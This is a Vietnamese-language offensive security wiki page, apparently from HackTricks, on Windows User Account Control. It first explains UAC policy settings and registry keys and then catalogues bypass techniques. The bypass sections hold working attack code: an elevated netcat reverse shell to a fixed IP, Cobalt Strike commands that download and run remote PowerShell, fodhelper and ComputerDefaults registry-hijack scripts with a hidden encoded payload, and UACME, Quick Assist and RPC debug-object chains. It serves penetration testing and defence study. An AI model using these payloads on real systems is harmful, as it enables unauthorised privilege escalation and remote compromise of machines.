# <span class="translation-source-anchor" id="uac---user-account-control"></span>UAC - Kiểm soát Tài khoản Người dùng

{{#include ../../banners/hacktricks-training.md}}

## UAC

[Kiểm soát Tài khoản Người dùng (UAC)](https://docs.microsoft.com/en-us/windows/security/identity-protection/user-account-control/how-user-account-control-works) là một tính năng cho phép **hiển thị lời nhắc chấp thuận đối với các hoạt động cần quyền nâng cao**. Ứng dụng có các mức `integrity` khác nhau, và một chương trình có **mức cao** có thể thực hiện những tác vụ **có khả năng gây nguy hại cho hệ thống**. Khi UAC được bật, các ứng dụng và tác vụ luôn **chạy trong ngữ cảnh bảo mật của tài khoản không phải quản trị viên** , trừ khi quản trị viên chủ động cho phép các ứng dụng/tác vụ này có quyền truy cập cấp quản trị viên vào hệ thống để chạy. Đây là một tính năng tiện lợi giúp bảo vệ quản trị viên khỏi những thay đổi ngoài ý muốn, nhưng không được xem là ranh giới bảo mật.<sup>[[2]](#references)</sup>

Để biết thêm thông tin về các mức toàn vẹn:


{{#ref}}
../windows-local-privilege-escalation/integrity-levels.md
{{#endref}}

Khi UAC được bật, người dùng quản trị viên sẽ được cấp 2 mã thông báo: một mã thông báo người dùng tiêu chuẩn để thực hiện các thao tác thông thường ở mức toàn vẹn trung bình, và một mã thông báo có quyền quản trị viên.

[Trang này](https://docs.microsoft.com/en-us/windows/security/identity-protection/user-account-control/how-user-account-control-works) giải thích chi tiết cách UAC hoạt động, bao gồm quy trình đăng nhập, trải nghiệm người dùng, và kiến trúc UAC.<sup>[[2]](#references)</sup> Quản trị viên có thể sử dụng các chính sách bảo mật để định cấu hình cách UAC hoạt động phù hợp với tổ chức của mình ở cấp cục bộ (bằng secpol.msc), hoặc cấu hình rồi triển khai thông qua Đối tượng Chính sách Nhóm (GPO) trong môi trường miền Active Directory. Các cài đặt khác nhau được trình bày chi tiết [tại đây](https://docs.microsoft.com/en-us/windows/security/identity-protection/user-account-control/user-account-control-security-policy-settings). Có 10 cài đặt Chính sách Nhóm có thể được thiết lập cho UAC. Bảng sau cung cấp thêm chi tiết:

| Cài đặt Chính sách Nhóm                                                                                                                                                                                                                                                                                                                                                           | Khóa đăng ký                | Cài đặt mặc định                                              |
| ------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------ | --------------------------- | ------------------------------------------------------------ |
| [Kiểm soát Tài khoản Người dùng: Chế độ Phê duyệt của Quản trị viên cho tài khoản Quản trị viên tích hợp sẵn](https://docs.microsoft.com/en-us/windows/security/identity-protection/user-account-control/user-account-control-security-policy-settings#user-account-control-admin-approval-mode-for-the-built-in-administrator-account)                                                                                                           | `HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System\FilterAdministratorToken`   | `0` (Đã tắt)                                             |
| [Kiểm soát Tài khoản Người dùng: Cách hiển thị lời nhắc nâng quyền cho quản trị viên trong Chế độ Phê duyệt của Quản trị viên](https://docs.microsoft.com/en-us/windows/security/identity-protection/user-account-control/user-account-control-security-policy-settings#user-account-control-behavior-of-the-elevation-prompt-for-administrators-in-admin-approval-mode)                                                                     | `HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System\ConsentPromptBehaviorAdmin` | `5` (Yêu cầu chấp thuận đối với tệp nhị phân không phải Windows trên màn hình nền bảo mật) |
| [Kiểm soát Tài khoản Người dùng: Cách hiển thị lời nhắc nâng quyền cho người dùng tiêu chuẩn](https://docs.microsoft.com/en-us/windows/security/identity-protection/user-account-control/user-account-control-security-policy-settings#user-account-control-behavior-of-the-elevation-prompt-for-standard-users)                                                                                                             | `HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System\ConsentPromptBehaviorUser`  | `1` (Yêu cầu thông tin xác thực trên màn hình nền bảo mật)         |
| [Kiểm soát Tài khoản Người dùng: Phát hiện cài đặt ứng dụng và yêu cầu nâng quyền](https://docs.microsoft.com/en-us/windows/security/identity-protection/user-account-control/user-account-control-security-policy-settings#user-account-control-detect-application-installations-and-prompt-for-elevation)                                                                                                 | `HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System\EnableInstallerDetection`   | `1` (Đã bật; mặc định bị tắt trong phiên bản Enterprise)           |
| [Kiểm soát Tài khoản Người dùng: Chỉ nâng quyền cho các tệp thực thi đã được ký và xác thực](https://docs.microsoft.com/en-us/windows/security/identity-protection/user-account-control/user-account-control-security-policy-settings#user-account-control-only-elevate-executables-that-are-signed-and-validated)                                                             | `HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System\ValidateAdminCodeSignatures` | `0` (Đã tắt)                                             |
| [Kiểm soát Tài khoản Người dùng: Chỉ nâng quyền cho các ứng dụng UIAccess được cài đặt ở vị trí an toàn](https://docs.microsoft.com/en-us/windows/security/identity-protection/user-account-control/user-account-control-security-policy-settings#user-account-control-only-elevate-uiaccess-applications-that-are-installed-in-secure-locations)                                                             | `HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System\EnableSecureUIAPaths`       | `1` (Đã bật)                                              |
| [Kiểm soát Tài khoản Người dùng: Chạy tất cả quản trị viên ở Chế độ Phê duyệt của Quản trị viên](https://docs.microsoft.com/en-us/windows/security/identity-protection/user-account-control/user-account-control-security-policy-settings#user-account-control-run-all-administrators-in-admin-approval-mode)                                                                                                                            | `HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System\EnableLUA`                  | `1` (Đã bật)                                              |
| [Kiểm soát Tài khoản Người dùng: Cho phép ứng dụng UIAccess yêu cầu nâng quyền mà không sử dụng màn hình nền an toàn](https://docs.microsoft.com/en-us/windows/security/identity-protection/user-account-control/user-account-control-security-policy-settings#user-account-control-allow-uiaccess-applications-to-prompt-for-elevation-without-using-the-secure-desktop)                                   | `HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System\EnableUIADesktopToggle`     | `0` (Đã tắt)                                             |
| [Kiểm soát Tài khoản Người dùng: Chuyển sang màn hình nền an toàn khi yêu cầu nâng quyền](https://docs.microsoft.com/en-us/windows/security/identity-protection/user-account-control/user-account-control-security-policy-settings#user-account-control-switch-to-the-secure-desktop-when-prompting-for-elevation)                                                                               | `HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System\PromptOnSecureDesktop`      | `1` (Đã bật)                                              |
| [Kiểm soát Tài khoản Người dùng: Ảo hóa các lỗi ghi tệp và sổ đăng ký sang vị trí riêng cho từng người dùng](https://docs.microsoft.com/en-us/windows/security/identity-protection/user-account-control/user-account-control-security-policy-settings#user-account-control-virtualize-file-and-registry-write-failures-to-per-user-locations)                                                                     | `HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System\EnableVirtualization`       | `1` (Đã bật)                                              |

### <span class="translation-source-anchor" id="policies-for-installing-software-on-windows"></span>Chính sách cài đặt phần mềm trên Windows

Theo mặc định, **chính sách bảo mật cục bộ** ("secpol.msc" trên hầu hết hệ thống) được cấu hình để **ngăn người dùng không phải quản trị viên cài đặt phần mềm**. Điều này có nghĩa là ngay cả khi người dùng không phải quản trị viên có thể tải trình cài đặt phần mềm của bạn, họ cũng không thể chạy nó nếu không có tài khoản quản trị viên.

### <span class="translation-source-anchor" id="registry-keys-to-force-uac-to-ask-for-elevation"></span>Các khóa sổ đăng ký để buộc UAC yêu cầu nâng quyền

Là người dùng tiêu chuẩn không có quyền quản trị viên, bạn có thể đảm bảo tài khoản "tiêu chuẩn" được UAC **nhắc nhập thông tin xác thực** khi cố thực hiện một số thao tác. Thao tác này đòi hỏi phải sửa đổi một số **khóa sổ đăng ký**, việc này cần quyền quản trị viên, trừ khi có **cách vượt qua UAC** hoặc kẻ tấn công đã đăng nhập với tư cách quản trị viên.

Ngay cả khi người dùng thuộc nhóm **Administrators** , những thay đổi này vẫn buộc người dùng **nhập lại thông tin xác thực tài khoản** để thực hiện các thao tác quản trị.

**Trên thực tế, cách này chỉ hữu ích khi bạn đã có mã thông báo được nâng quyền, có cách vượt qua UAC hoặc có cấu hình sai cho phép bạn thay đổi các khóa này; nếu không, thao tác ghi vào sổ đăng ký sẽ bị chặn.**

Các khóa và mục sổ đăng ký cần thay đổi như sau (giá trị mặc định được ghi trong ngoặc đơn):

- `HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System`:
  - `ConsentPromptBehaviorUser` = 1 (3)
  - `ConsentPromptBehaviorAdmin` = 1 (5)
  - `PromptOnSecureDesktop` = 1 (1)

Bạn cũng có thể thực hiện việc này theo cách thủ công thông qua công cụ Chính sách Bảo mật Cục bộ. Sau khi thay đổi, các thao tác quản trị sẽ yêu cầu người dùng nhập lại thông tin xác thực.

### <span class="translation-source-anchor" id="note"></span>Lưu ý

**Kiểm soát Tài khoản Người dùng không phải là ranh giới bảo mật.** Do đó, người dùng tiêu chuẩn không thể thoát khỏi tài khoản của mình và giành quyền quản trị viên nếu không có lỗ hổng khai thác nâng quyền cục bộ.

### <span class="translation-source-anchor" id="ask-for-full-computer-access-to-a-user"></span>Yêu cầu người dùng cấp "quyền truy cập toàn bộ máy tính"

```powershell
hostname | Set-Clipboard
Enable-PSRemoting -SkipNetworkProfileCheck -Force

cd C:\Users\hacedorderanas\Desktop
New-PSSession -Name "Case ID: 1527846" -ComputerName hostname
Enter-PSSession -ComputerName hostname
```

### <span class="translation-source-anchor" id="uac-privileges"></span>Đặc quyền UAC

- Chế độ Bảo vệ của Internet Explorer sử dụng các kiểm tra tính toàn vẹn để ngăn các tiến trình có mức toàn vẹn cao (như trình duyệt web) truy cập dữ liệu có mức toàn vẹn thấp (như thư mục tệp Internet tạm thời). Việc này được thực hiện bằng cách chạy trình duyệt với mã thông báo có mức toàn vẹn thấp. Khi trình duyệt tìm cách truy cập dữ liệu được lưu trong vùng có mức toàn vẹn thấp, hệ điều hành sẽ kiểm tra mức toàn vẹn của tiến trình và cấp quyền truy cập tương ứng. Tính năng này giúp ngăn các cuộc tấn công thực thi mã từ xa truy cập dữ liệu nhạy cảm trên hệ thống.
- Khi người dùng đăng nhập vào Windows, hệ thống tạo một mã thông báo truy cập có chứa danh sách các đặc quyền của người dùng. Đặc quyền được định nghĩa là sự kết hợp giữa quyền và khả năng của người dùng. Mã thông báo cũng chứa danh sách thông tin xác thực của người dùng, được dùng để xác thực người dùng với máy tính và các tài nguyên trên mạng.

### <span class="translation-source-anchor" id="autoadminlogon"></span>Đăng nhập quản trị tự động

Để cấu hình Windows tự động đăng nhập một người dùng cụ thể khi khởi động, hãy đặt **khóa đăng ký `AutoAdminLogon`**. Tính năng này hữu ích trong môi trường kiosk hoặc cho mục đích kiểm thử. Chỉ sử dụng tính năng này trên các hệ thống an toàn, vì mật khẩu sẽ bị lộ trong sổ đăng ký.

Đặt các khóa sau bằng Trình chỉnh sửa sổ đăng ký hoặc `reg add`:

- `HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon`:
  - `AutoAdminLogon` = 1
  - `DefaultUsername` = tên người dùng
  - `DefaultPassword` = mật khẩu

Để khôi phục cách đăng nhập thông thường, đặt `AutoAdminLogon` thành 0.

## <span class="translation-source-anchor" id="uac-bypass"></span>Vượt qua UAC

> [!TIP]
> Lưu ý rằng nếu bạn có quyền truy cập giao diện đồ họa của máy nạn nhân, việc vượt qua UAC khá đơn giản vì bạn chỉ cần nhấp vào "Có" khi lời nhắc UAC xuất hiện

Cần vượt qua UAC trong tình huống sau: **UAC đang được bật, tiến trình của bạn đang chạy trong ngữ cảnh có mức toàn vẹn trung bình và tài khoản người dùng của bạn thuộc nhóm quản trị viên**.

Cần lưu ý rằng **vượt qua UAC khó hơn nhiều nếu UAC được đặt ở mức bảo mật cao nhất (Luôn luôn) so với các mức khác (Mặc định).**

### <span class="translation-source-anchor" id="fast-triage-from-a-medium-integrity-shell"></span>Phân loại nhanh từ shell có mức toàn vẹn trung bình

Trước khi thử vượt qua, hãy xác nhận bạn đang ở đúng tình huống và đối chiếu phiên bản hệ thống của máy với các phương pháp đã biết là hoạt động:

```powershell
whoami /groups
reg query HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System /v EnableLUA
reg query HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System /v ConsentPromptBehaviorAdmin
reg query HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System /v PromptOnSecureDesktop
powershell -c "Get-ItemProperty 'HKLM:\SOFTWARE\Microsoft\Windows NT\CurrentVersion' | select ProductName,DisplayVersion,CurrentBuild,UBR"
schtasks /Query /TN "\Microsoft\Windows\DiskCleanup\SilentCleanup"
```

Ghi chú thực tế:
- Nếu `EnableLUA=0`, bạn không cần vượt qua UAC: bất kỳ mã thông báo quản trị nào cũng có thể trực tiếp yêu cầu mức toàn vẹn cao.
- `ConsentPromptBehaviorAdmin=2` hoặc `5` là tình huống phổ biến cho các phương pháp tự động nâng quyền / vượt qua dựa trên COM.
- `Always Notify` làm tăng mức độ khó, nhưng bạn vẫn nên kiểm thử chính xác phiên bản hệ thống thay vì mặc định cho rằng sẽ thất bại: UACME vẫn theo dõi một số phương pháp `AlwaysNotify compatible` trên các bản dựng Windows hiện đại.<sup>[[3]](#references)</sup>

### <span class="translation-source-anchor" id="uac-disabled"></span>UAC đã bị vô hiệu hóa

Nếu UAC đã bị vô hiệu hóa (`ConsentPromptBehaviorAdmin` là **`0`**), bạn có thể **thực thi một shell ngược với quyền quản trị viên** (mức toàn vẹn cao) bằng cách dùng một thứ như sau:

```bash
#Put your reverse shell instead of "calc.exe"
Start-Process powershell -Verb runAs "calc.exe"
Start-Process powershell -Verb runAs "C:\Windows\Temp\nc.exe -e powershell 10.10.14.7 4444"
```

#### <span class="translation-source-anchor" id="uac-bypass-with-token-duplication"></span>Vượt qua UAC bằng cách sao chép token

- [https://ijustwannared.team/2017/11/05/uac-bypass-with-token-duplication/](https://ijustwannared.team/2017/11/05/uac-bypass-with-token-duplication/)
- [https://www.tiraniddo.dev/2018/10/farewell-to-token-stealing-uac-bypass.html](https://www.tiraniddo.dev/2018/10/farewell-to-token-stealing-uac-bypass.html)

### <span class="translation-source-anchor" id="local-rpc--reusable-debug-object"></span>RPC cục bộ + đối tượng gỡ lỗi có thể tái sử dụng

Giao diện RPC cục bộ AppInfo `201ef99a-7fa0-444c-9399-19ba84f12a1a` có thể tạo một tiến trình với chức năng gỡ lỗi được bật. Các tiến trình được tạo bằng gỡ lỗi trên cùng một luồng dùng chung đối tượng gỡ lỗi của luồng đó; một sự kiện gỡ lỗi khi tạo tiến trình mang theo một handle tiến trình có toàn quyền truy cập, ngay cả khi kết quả RPC chỉ cấp quyền truy cập hạn chế. Điều này biến việc tái sử dụng đối tượng gỡ lỗi thành một thủ thuật UAC dành cho thành viên nhóm Administrators có mức toàn vẹn trung bình.<sup>[[11]](#references)[[12]](#references)</sup>

Một chuỗi thao tác thực tế là:<sup>[[11]](#references)[[12]](#references)</sup>

1. Gọi phương thức RPC cục bộ (trực tiếp hoặc thông qua `NdrAsyncClientCall`) để tạo một tiến trình hy sinh không được nâng quyền, đồng thời bật chức năng gỡ lỗi.
2. Truy vấn `ProcessDebugObjectHandle` bằng `NtQueryInformationProcess`, tách nó bằng `NtRemoveProcessDebug`, giữ lại đối tượng rồi chấm dứt tiến trình hy sinh.
3. Dùng cùng giao diện RPC để tạo một tiến trình đáng tin cậy tự động nâng quyền, sau đó gắn đối tượng đã lưu với luồng gọi thông qua `DbgUiSetThreadDebugObject`.
4. Gọi `WaitForDebugEvent` và lấy handle tiến trình `CREATE_PROCESS_DEBUG_EVENT`; sao chép handle bằng `NtDuplicateObject` trước khi tiếp tục.
5. Cung cấp handle đã sao chép cho `UpdateProcThreadAttribute(PROC_THREAD_ATTRIBUTE_PARENT_PROCESS, ...)` và khởi chạy payload bằng cấu trúc thông tin khởi động mở rộng. Cách này vừa tái sử dụng ngữ cảnh của tiến trình đã nâng quyền, vừa tạo cho tiến trình con một mối quan hệ tiến trình cha trông có vẻ đáng tin cậy.

Tìm kiếm chuỗi thao tác ngắn này thay vì chỉ tìm tệp nhị phân tự động nâng quyền: tạo tiến trình qua RPC AppInfo cục bộ, truy vấn `ProcessDebugObjectHandle`, tách/gắn lại trình gỡ lỗi, sự kiện gỡ lỗi tạo tiến trình ngay lập tức, sao chép handle, và một tiến trình con có tiến trình cha được ghi nhận không khớp với tiến trình đã thực hiện các API tạo tiến trình.<sup>[[12]](#references)</sup>

### <span class="translation-source-anchor" id="very-basic-uac-bypass-full-file-system-access"></span>Thủ thuật "vượt qua" UAC **rất** cơ bản (toàn quyền truy cập hệ thống tệp)

Nếu bạn có shell với một người dùng thuộc nhóm Administrators, bạn có thể **gắn kết thư mục chia sẻ C$** qua SMB (hệ thống tệp) cục bộ vào một ổ đĩa mới và sẽ có **quyền truy cập vào mọi thứ trong hệ thống tệp** (kể cả thư mục nhà của Administrator).

> [!WARNING]
> **Có vẻ thủ thuật này không còn hoạt động nữa**

```bash
net use Z: \\127.0.0.1\c$
cd C$

#Or you could just access it:
dir \\127.0.0.1\c$\Users\Administrator\Desktop
```

### <span class="translation-source-anchor" id="uac-bypass-with-cobalt-strike"></span>Vượt qua UAC bằng Cobalt Strike

Các kỹ thuật Cobalt Strike chỉ hoạt động nếu UAC không được đặt ở mức bảo mật cao nhất

```bash
# UAC bypass via token duplication
elevate uac-token-duplication [listener_name]
# UAC bypass via service
elevate svc-exe [listener_name]

# Bypass UAC with Token Duplication
runasadmin uac-token-duplication powershell.exe -nop -w hidden -c "IEX ((new-object net.webclient).downloadstring('http://10.10.5.120:80/b'))"
# Bypass UAC with CMSTPLUA COM interface
runasadmin uac-cmstplua powershell.exe -nop -w hidden -c "IEX ((new-object net.webclient).downloadstring('http://10.10.5.120:80/b'))"
```

**Empire** và **Metasploit** cũng có một số mô-đun để **vượt qua** **UAC**.

### <span class="translation-source-anchor" id="elevated-com-interfaces-icmluautil--cmstplua"></span>Giao diện COM đã nâng quyền (`ICMLuaUtil` / `CMSTPLUA`)

Các đối tượng COM tự động nâng quyền vẫn là một bề mặt UAC thực tiễn trên các bản dựng hiện đại. UACME vẫn ghi nhận `ICMLuaUtil` hoạt động trên các nhánh Windows hiện tại, và các công cụ tấn công liên tục điều chỉnh cách khai thác `CMSTPLUA` bằng cách kết hợp một tiến trình trên màn hình tương tác, thực thi 64 bit, và đôi khi giả mạo PEB/tiến trình trước khi gọi COM Elevation Moniker.<sup>[[3]](#references)</sup>

Mẹo thực tế:
- Ưu tiên tiến trình **64-bit** trong **phiên tương tác** của người dùng (thường là `explorer.exe` hoặc tiến trình con của nó).
- Nếu shell thô không hoạt động, hãy thử lại bằng cách triển khai BOF / UACME thay vì dùng trình bao bọc `CreateProcess` đơn giản.
- Dự kiến tiến trình con sẽ chạy trong một **tiến trình riêng có quyền nâng cao**; nhiều BOF không nâng quyền trực tiếp cho beacon hiện tại.

### KRBUACBypass

Tài liệu và công cụ tại [https://github.com/wh0amitz/KRBUACBypass](https://github.com/wh0amitz/KRBUACBypass)

### <span class="translation-source-anchor" id="uac-bypass-exploits"></span>Khai thác bỏ qua UAC

[**UACME**](https://github.com/hfiref0x/UACME) là tập hợp các kỹ thuật bỏ qua UAC. Biên dịch bằng Visual Studio hoặc MSBuild; quá trình dựng tạo ra một số tệp thực thi (ví dụ: `Source\Akagi\output\x64\Debug\Akagi.exe`), vì vậy hãy chọn phương pháp phù hợp với bản dựng mục tiêu.<sup>[[3]](#references)</sup>\
Hãy cẩn thận: một số cách bỏ qua sẽ khởi chạy chương trình hoặc lời nhắc hiển thị, có thể khiến người dùng chú ý.<sup>[[3]](#references)</sup>

UACME có **phiên bản bản dựng mà từ đó mỗi kỹ thuật bắt đầu hoạt động**.<sup>[[3]](#references)</sup> Bạn có thể tìm kiếm kỹ thuật ảnh hưởng đến các phiên bản của mình:

```powershell
PS C:\> [environment]::OSVersion.Version

Major  Minor  Build  Revision
-----  -----  -----  --------
10     0      14393  0
```

Ngoài ra, dùng trang [này](https://en.wikipedia.org/wiki/Windows_10_version_history), bạn có thể xác định bản phát hành Windows `1607` từ các phiên bản bản dựng.

Quy trình thực tế là trước tiên **đánh giá bản dựng của máy chủ**, rồi mới chạy phương pháp tương ứng:

```cmd
python main.py --scan uac
Akagi64.exe 33 C:\Windows\System32\cmd.exe
```

- `WinPwnage` nhanh chóng đối chiếu bản dựng cục bộ với các phương pháp UAC đã biết, hữu ích để loại bỏ nhanh các PoC không còn hiệu quả.<sup>[[4]](#references)</sup>
- `UACME` vẫn là danh mục công khai tốt nhất để đối chiếu cách bỏ qua với một bản dựng cụ thể. Phiên bản 3.7.1 bổ sung các phương pháp 83–85, trong khi bản phát hành trước đó đã kiểm thử lại các phương pháp hiện có với **Windows 11 25H2**; hãy kiểm tra lại bảng phương pháp và ghi chú phát hành thay vì cho rằng PoC cũ vẫn hoạt động như trước.<sup>[[3]](#references)[[9]](#references)</sup>

### <span class="translation-source-anchor" id="always-notify-capable-wnfuiaccess-chains-uacme-371"></span>Chuỗi WNF/UIAccess hoạt động với Always Notify (UACME 3.7.1)

`Always Notify` không loại bỏ mọi cách bỏ qua UAC. UACME 3.7.1 triển khai ba phương pháp x64 mới kết hợp trạng thái môi trường/giao thức do người dùng kiểm soát với hành vi của tác vụ đã lên lịch hoặc UIAccess có quyền nâng cao, đồng thời đánh dấu tất cả là tương thích với `AlwaysNotify compatible`:<sup>[[3]](#references)[[9]](#references)</sup>

- **83 — UnifiedConsent:** chuyển hướng `SystemRoot` để WNF được kích hoạt `\Microsoft\Windows\ConsentUX\UnifiedConsent\UnifiedConsentSyncTask` khiến `taskhostw.exe` chạy với quyền nâng cao nạp thư viện phụ `unifiedconsent.dll`. UACME theo dõi phương pháp này từ bản dựng Windows 10 19041.
- **84 — TabTip:** dùng cùng nguyên thủy biến môi trường với UIAccess `TabTip.exe`, tiến trình này nạp `windows.storage.dll`, `ApplicationTargetedFeatureDatabase.dll` hoặc `rsaenh.dll` tùy theo bản dựng, rồi chuyển hướng từ ngữ cảnh UIAccess có mức toàn vẹn cao thu được. UACME theo dõi phương pháp này từ Windows 8.1 / Server 2016.
- **85 — Narrator:** chiếm quyền giao thức `feedback-hub` dành riêng cho từng người dùng, điều khiển Narrator bằng `Alt+CapsLock+F`, rồi chạy bản sao có thể ghi của `osk.exe` để nạp thư viện phụ `OskSupport.dll`. Cách này yêu cầu màn hình nền tương tác và được theo dõi từ Windows 10 1809 / Server 2019.

Sau khi tạo các đơn vị payload và Akagi theo tài liệu của UACME, hãy gọi số phương pháp tương ứng (lệnh tùy chọn mặc định là `cmd.exe`):

```cmd
Akagi64.exe 83 C:\Windows\System32\cmd.exe
Akagi64.exe 84 C:\Windows\System32\cmd.exe
Akagi64.exe 85 C:\Windows\System32\cmd.exe
```

Các phương pháp 84 và 85 phụ thuộc vào UIAccess/tương tác với màn hình nền, vì vậy đừng mong chúng hoạt động nguyên trạng từ Session 0 hoặc shell dịch vụ không tương tác. Cả ba đều thao túng trạng thái môi trường/giao thức và triển khai các DLL; hãy kiểm tra phần triển khai và xóa các tạo tác đó sau khi thử nghiệm.<sup>[[3]](#references)[[9]](#references)</sup>

### <span class="translation-source-anchor" id="quick-assist-webview2-loader-override-always-notify"></span>Ghi đè trình tải WebView2 của Quick Assist (Luôn thông báo)

Trong UAC cổ điển, `QuickAssist.exe` được ký và có UIAccess có thể khởi chạy mà không cần lời nhắc xác nhận, ngay cả khi đặt **Luôn thông báo**. Trình tải WebView2 của ứng dụng chấp nhận giá trị ghi đè theo người dùng `HKCU\Software\Policies\Microsoft\Edge\WebView2\BrowserExecutableFolder`, với giá trị chuỗi `QuickAssist.exe` trỏ đến thư mục đã chọn. Nếu thư mục đó chứa DLL của kẻ tấn công tại `EBWebView\x64\EmbeddedBrowserWebView.dll` (hoặc `x86` với bản dựng 32 bit), DLL sẽ được tải bên trong tiến trình UIAccess có tính toàn vẹn cao. Đây **chưa phải là mã thông báo quản trị viên**: để có đặc quyền quản trị, hãy chuyển sang một tiến trình có tính toàn vẹn cao hiện có với cửa sổ trên cùng màn hình nền, hoặc khởi chạy một tác vụ nâng quyền có thể truy cập để tạo tiến trình đó, bằng cách dùng [quy trình móc cửa sổ/handle tiến trình UIAccess](../windows-local-privilege-escalation/uiaccess-admin-protection-bypass.md#why-uiaccess-enables-an-admin-protection-escape).<sup>[[17]](#references)[[18]](#references)[[19]](#references)</sup>

PoC gốc đóng gói DLL WebView2 và tài nguyên phiên bản, ghi giá trị ghi đè tạm thời, khởi chạy `ms-quick-assist:` rồi xóa các cấu phần của nó sau đó. Hãy xây dựng PoC cùng DLL mẫu, sau đó kiểm thử từ một phiên máy khách tương tác đã cài Quick Assist và WebView2; phương thức **81** trong UACME là một cách triển khai khác. Đừng cho rằng cách này hoạt động trên các bản dựng **Bảo vệ quản trị viên** hiện tại: Microsoft đã thay đổi cách khởi chạy UIAccess để dùng mã thông báo quản trị viên bóng đã lọc, qua đó loại bỏ điều kiện tiên quyết về hồ sơ người dùng dùng chung của cách ghi đè trình tải này.<sup>[[17]](#references)[[3]](#references)[[19]](#references)</sup>

```cmd
QuickAssist_UAC_Bypass.exe OskSupport.dll
```

### <span class="translation-source-anchor" id="uac-bypass--fodhelperexe-registry-hijack"></span>Bỏ qua UAC – fodhelper.exe (chiếm quyền Registry)

Tệp nhị phân đáng tin cậy `fodhelper.exe` được tự động nâng quyền trên các phiên bản Windows hiện đại. Khi khởi chạy, nó truy vấn đường dẫn Registry theo người dùng bên dưới mà không xác thực động từ `DelegateExecute`. Đặt một lệnh tại đó cho phép tiến trình có Tính toàn vẹn trung bình (người dùng thuộc nhóm Administrators) khởi chạy tiến trình có Tính toàn vẹn cao mà không cần lời nhắc UAC.

Đường dẫn Registry được fodhelper truy vấn:
```text
HKCU\Software\Classes\ms-settings\Shell\Open\command
```

<details>
<summary>Các bước PowerShell (đặt tải trọng của bạn rồi kích hoạt)</summary>

```powershell
# Optional: from a 32-bit shell on 64-bit Windows, spawn a 64-bit PowerShell for stability
C:\\Windows\\sysnative\\WindowsPowerShell\\v1.0\\powershell -nop -w hidden -c "$PSVersionTable.PSEdition"

# 1) Create the vulnerable key and values
New-Item -Path "HKCU:\Software\Classes\ms-settings\Shell\Open\command" -Force | Out-Null
New-ItemProperty -Path "HKCU:\Software\Classes\ms-settings\Shell\Open\command" -Name "DelegateExecute" -Value "" -Force | Out-Null

# 2) Set default command to your payload (example: reverse shell or cmd)
# Replace <BASE64_PS> with your base64-encoded PowerShell (or any command)
Set-ItemProperty -Path "HKCU:\Software\Classes\ms-settings\Shell\Open\command" -Name "(default)" -Value "powershell -ExecutionPolicy Bypass -WindowStyle Hidden -e <BASE64_PS>" -Force

# 3) Trigger auto-elevation
Start-Process -FilePath "C:\\Windows\\System32\\fodhelper.exe"

# 4) (Recommended) Cleanup
Remove-Item -Path "HKCU:\Software\Classes\ms-settings\Shell\Open" -Recurse -Force
```

</details>
Notes:
- Hoạt động khi người dùng hiện tại là thành viên của Administrators và cấp UAC được đặt mặc định/nới lỏng (không phải Luôn thông báo kèm các hạn chế bổ sung).
- Dùng đường dẫn `sysnative` để khởi chạy PowerShell 64 bit từ một tiến trình 32 bit trên Windows 64 bit.
- Tải trọng có thể là bất kỳ lệnh nào (PowerShell, cmd hoặc đường dẫn EXE). Để tránh bị chú ý, không dùng giao diện nhắc nhập.

#### <span class="translation-source-anchor" id="computerdefaultsexe-trigger-for-the-same-ms-settings-handler"></span>Kích hoạt bằng `ComputerDefaults.exe` cho cùng trình xử lý `ms-settings`

`ComputerDefaults.exe` phân giải cùng liên kết `ms-settings\Shell\Open\command` theo người dùng như `fodhelper.exe`.<sup>[[13]](#references)[[14]](#references)</sup> Sau khi đặt lệnh mặc định và giá trị `DelegateExecute` rỗng ở trên, hãy dùng `Start-Process "$env:WINDIR\System32\ComputerDefaults.exe"` làm cách kích hoạt thay thế; đừng lặp lại bước thiết lập Registry.<sup>[[13]](#references)[[14]](#references)</sup> Các điều kiện tiên quyết về tài khoản quản trị có tính toàn vẹn trung bình và chính sách UAC trong các ghi chú về `fodhelper.exe` ở trên vẫn áp dụng.<sup>[[2]](#references)[[3]](#references)</sup> UACME ghi nhận cách kích hoạt này từ Windows 10 RS4 (bản dựng 17134), vì vậy hãy xác minh trên bản dựng mục tiêu.<sup>[[3]](#references)</sup>

#### <span class="translation-source-anchor" id="curverextension-hijack-variant-hkcu-only"></span>Biến thể chiếm quyền CurVer/đuôi tệp (chỉ HKCU)

Các mẫu gần đây lạm dụng `fodhelper.exe` không dùng `DelegateExecute`, mà thay vào đó **chuyển hướng ProgID `ms-settings`** thông qua giá trị `CurVer` theo người dùng. Tệp nhị phân tự động nâng quyền vẫn phân giải trình xử lý trong `HKCU`, nên không cần mã thông báo quản trị viên để tạo các khóa:<sup>[[5]](#references)</sup>

```powershell
# Point ms-settings to a custom extension (.thm) and map that extension to our payload
New-Item -Path "HKCU:\Software\Classes\.thm\Shell\Open" -Force | Out-Null
New-ItemProperty -Path "HKCU:\Software\Classes\.thm\Shell\Open\command" -Name "(default)" -Value "C:\\ProgramData\\rKXujm.exe" -Force | Out-Null
Set-ItemProperty -Path "HKCU:\Software\Classes\ms-settings" -Name "CurVer" -Value ".thm" -Force

Start-Process "C:\\Windows\\System32\\fodhelper.exe"   # auto-elevates and runs rKXujm.exe
```

